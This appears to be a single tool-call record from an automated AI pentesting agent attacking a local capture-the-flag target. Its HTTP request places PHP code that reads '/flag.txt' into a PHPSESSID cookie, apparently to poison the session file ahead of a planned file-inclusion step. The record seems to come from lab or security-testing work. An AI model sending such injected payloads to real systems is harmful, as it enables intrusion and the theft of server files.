# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应头是否返回Set-Cookie及会话ID格式","directly_call_identifier":"session_cookie_pollution_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: PHPSESSID=\u003c?php echo file_get_contents('/flag.txt'); ?\u003e","keyword":"PHPSESSID","method":"GET","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"next_movements":[{"id":"session_file_inclusion","op":"doing"}]}
```

